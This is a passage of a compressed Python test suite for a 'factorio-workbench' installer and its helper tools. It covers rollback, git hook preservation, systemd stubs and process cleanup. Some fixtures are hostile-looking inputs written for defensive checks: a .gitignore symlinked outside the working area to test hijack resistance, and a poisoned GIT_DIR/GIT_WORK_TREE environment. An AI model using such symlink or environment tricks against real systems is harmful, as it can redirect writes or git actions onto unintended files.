 e6s=dict(e6,PATH=f"{sc_bin}:{e6['PATH']}",WB_SIMULATE_CHECK_FAIL='1',FAIL_SC_ROLLBACK='1');assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],e6s).returncode!=0;pend6=h6/'.cache/factorio-workbench/install-tx/pending.json';assert pend6.is_file()and json.loads(pend6.read_text()).get('rollback_incomplete')is True;e6_retry=dict(e6,PATH=f"{sc_bin}:{e6['PATH']}");assert _run_t([str(REPO/'install.sh'),'check'],e6_retry).returncode!=0;assert not pend6.exists()and not(h6/'.local/share/factorio-workbench/manifest.json').exists();v7=tmp_path/'v7-41';(v7/'Plans').mkdir(parents=True);(v7/'.wb-archive-stage').mkdir(mode=0o700);hijack7=tmp_path/'hijacked-outside41.txt';(v7/'.wb-archive-stage/.gitignore').symlink_to(hijack7);st7_sym=tmp_path/'st7-sym';st7_real=tmp_path/'st7-real';st7_real.mkdir();st7_sym.symlink_to(st7_real);(h_sym/'.cache').symlink_to(st7_real)
 s7=tmp_path/'s7-lab';s7.mkdir();(s7/'ok.md').write_text('# ok\n');old_e7= {k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE','TMPDIR')};os.environ.update({'HOME':str(h_sym),'VAULT_DIR':str(v7),'FACTORIO_WB_STATE':str(st7_sym),'TMPDIR':str(st7_sym)})
 try:
  rc7=arch_mod.main([str(s7),str(v7/'Plans/2026-12-27-s7')])
 finally:
  for k7,val7 in old_e7.items():
   if val7 is None:os.environ.pop(k7,None)
   else:os.environ[k7] =val7
 assert rc7==2 and not hijack7.exists();pid_f8=tmp_path/'bg8.pid';bg_sh8=tmp_path/'spawn-bg8.sh';_stub(bg_sh8,f'#!/bin/sh\npython3 -c "import time; time.sleep(30)" </dev/null >/dev/null 2>&1 &\necho $! > {str(pid_f8)!r}\necho ok\n');rc8,out8,_=wbs_mod._run_tracked_probe([str(bg_sh8)],timeout=2.0);assert rc8==0 and out8.strip() =='ok';_t41.sleep(0.05);bg_pid8=int(pid_f8.read_text().strip());alive8=False
 try:
  os.kill(bg_pid8,0);st8=Path(f'/proc/{bg_pid8}/stat')
  if st8.exists()and ') Z ' not in st8.read_text(encoding='utf-8',errors='replace'):alive8=True
 except ProcessLookupError:alive8=False
 assert not alive8,f'redirected probe grandchild {bg_pid8} survived!'

def test_round42_codex_final_signoff(tmp_path:Path):
 import shutil as _sh42,sys as _sys
 for sp42 in(str(REPO),str(REPO/'lib')):
  if sp42 not in _sys.path:_sys.path.insert(0,sp42)
 import install as _inst42,wbclean as _wbc42,wbverify as _wbv42;cr_mod=_load_script('cr_r42',REPO/'bin'/'cross-review');wbrun_mod=_load_script('wbr_r42',REPO/'bin'/'wb-run');real_git=REAL_GIT;ext_gh=tmp_path/'ext-gh42';ext_gh.mkdir();_stub(ext_gh/'pre-push','#!/bin/sh\necho EXT_HOOK_42\n');ino_gh=(ext_gh/'pre-push').lstat().st_ino;h1=tmp_path/'h1-42';(h1/'.local/share/factorio-workbench').mkdir(parents=True);(h1/'.local/share/factorio-workbench/git-hooks').symlink_to(ext_gh);assert _run_t([str(REPO/'install.sh')],_ec(h1)).returncode!=0;assert(ext_gh/'pre-push').lstat().st_ino==ino_gh and 'EXT_HOOK_42' in(ext_gh/'pre-push').read_text();h2=tmp_path/'h2-42';e2=_ec(h2);h2.mkdir(parents=True,exist_ok=True);gcfg2=h2/'.gitconfig';gcfg2.write_text('[user]\n\tname = T\n')
 def _lock_gcfg_on_check():
  gcfg2.write_text(gcfg2.read_text()+'\t# concurrent user comment\n');(h2/'.gitconfig.lock').write_text('locked\n')
 saved_e2={k:os.environ.get(k)for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','FACTORIO_WB_STATE','WB_SIMULATE_CHECK_FAIL')}
 for k2 in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME'):
  if k2 in e2:os.environ[k2]=e2[k2]
 os.environ['FACTORIO_WB_STATE']=str(h2/'.local/share/factorio-workbench/state');os.environ['WB_SIMULATE_CHECK_FAIL']='1';orig_chk42=_inst42.cmd_check
 def _wrapped_chk(a,quiet_fast=False):_lock_gcfg_on_check();return orig_chk42(a,quiet_fast=quiet_fast)
 _inst42.cmd_check=_wrapped_chk
 try:
  import argparse as _ap42;rc2=_inst42.run_install_with_rollback(_ap42.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=True,tx_id='',read_only=False))
 finally:
  _inst42.cmd_check=orig_chk42
  for k2,v2 in saved_e2.items():
   if v2 is None:os.environ.pop(k2,None)
   else:os.environ[k2]=v2
 pend2=h2/'.cache/factorio-workbench/install-tx/pending.json';mg_gh2=h2/'.local/share/factorio-workbench/git-hooks';assert rc2!=0 and pend2.is_file()and _wbv42._is_active_managed_pre_push(mg_gh2/'pre-push');(h2/'.gitconfig.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],e2).returncode!=0;assert not pend2.exists()and _run_t([real_git,'config','--file',str(gcfg2),'--get','core.hooksPath'],e2).returncode!=0 and 'concurrent user comment' in gcfg2.read_text();h3=tmp_path/'h3-42';e3=_ec(h3);sc3=tmp_path/'sc3-42';sc3.mkdir();st3=tmp_path/'st3-42';st3.mkdir();udir3=h3/'.config/systemd/user'
 _stub(sc3/'systemctl',f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(st3)!r});ud=pathlib.Path({str(udir3)!r})\nargs=[a for a in sys.argv[1:]if a not in('--user','--now')]\ncmd=args[0]if args else '';units=args[1:]\nif cmd in('enable','disable','start','stop'):\n for u in units:\n  if not(ud/u).is_file():sys.exit(1)\nif cmd in('is-enabled','is-active'):sys.exit(0 if(st/f'{{units[0]}}.{{cmd}}').exists()else 1)\nif cmd=='enable':\n for u in units:\n  (st/f'{{u}}.is-enabled').write_text('1')\n  if '--now' in sys.argv:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='disable':\n for u in units:(st/f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd=='start':\n for u in units:(st/f'{{u}}.is-active').write_text('1')\nif cmd=='stop':\n for u in units:(st/f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n")
 e3s=dict(e3,PATH=f"{sc3}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1');assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],e3s).returncode!=0;assert not(h3/'.cache/factorio-workbench/install-tx/pending.json').exists()and not list(st3.iterdir());h4=tmp_path/'h4-42';e4=_ec(h4);_inst_ok(e4);ra4=h4/'code/ra4';rb4=h4/'code/rb4';ch4=tmp_path/'ch4';ch4.mkdir()
 for rx in(ra4,rb4):_g(real_git,tmp_path,e4,'init','-q','-b','main',str(rx));_g(real_git,rx,e4,'config','user.email','t@e.com');_g(real_git,rx,e4,'config','user.name','T')
 (ra4/'ok.txt').write_text('ok\n');(ra4/'SHA256SUMS').write_text(__import__('hashlib').sha256(b'ok\n').hexdigest()+'  ok.txt\n');_gac(ra4,e4,'a','.');(rb4/'SHA256SUMS').write_text(('f'*64)+'  missing.bin\n');_gac(rb4,e4,'b','.');_g(real_git,rb4,e4,'config','--local','core.hooksPath',str(ch4));e4_poison=dict(e4,GIT_DIR=str(rb4/'.git'),GIT_WORK_TREE=str(rb4),GIT_COMMON_DIR=str(rb4/'.git'));assert _rc0([_lbin(h4,'wb-verify'),'--repo',str(ra4)],e4_poison);_g(real_git,ra4,e4,'worktree','add','-q','-b','wt-a4',str(tmp_path/'wta4'),'main');_g(real_git,rb4,e4,'checkout','-q','-b','precious-rb4');(rb4/'x').write_text('1');_gac(rb4,e4,'x','x');_g(real_git,rb4,e4,'checkout','-q','main');_g(real_git,rb4,e4,'checkout','-q','precious-rb4');assert _rc0([_lbin(h4,'wb-rm-worktree'),f"path:{tmp_path/'wta4'}",'--delete-branch','--force'],e4_poison)
 assert _run_t([real_git,'-C',str(rb4),'rev-parse','--verify','precious-rb4'],e4).returncode==0;mixed_j='{"event":"selected_adapter","name":"NVIDIA RTX","device_type":"DiscreteGpu","backend":"Vulkan","selected_adapter":{"name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}}';assert wbrun_mod.verify_adapter_records('bevy-vulkan',wbrun_mod.extract_selected_adapter_records(mixed_j))[0]is False;h7=tmp_path/'h7-42';(h7/'.cargo').mkdir(parents=True);ccfg7=h7/'.cargo/config.toml';ccfg7.write_text('[net]\nretry = 2\n');called_cb7=[];_wbc42.upsert_cargo_config(h7,dry=False,on_before_mutate=lambda d,t:called_cb7.append((d.read_text(),t.read_text())));assert len(called_cb7)==1 and '[profile.dev]' not in called_cb7[0][0]and '[profile.dev]' in called_cb7[0][1];fifo8=tmp_path/'fifo42';os.mkfifo(fifo8)
 assert _run_t([_lbin(h4,'cross-review'),'--kind','doc','--goal','g','--file',str(fifo8),'--dry-run'],e4).returncode==2
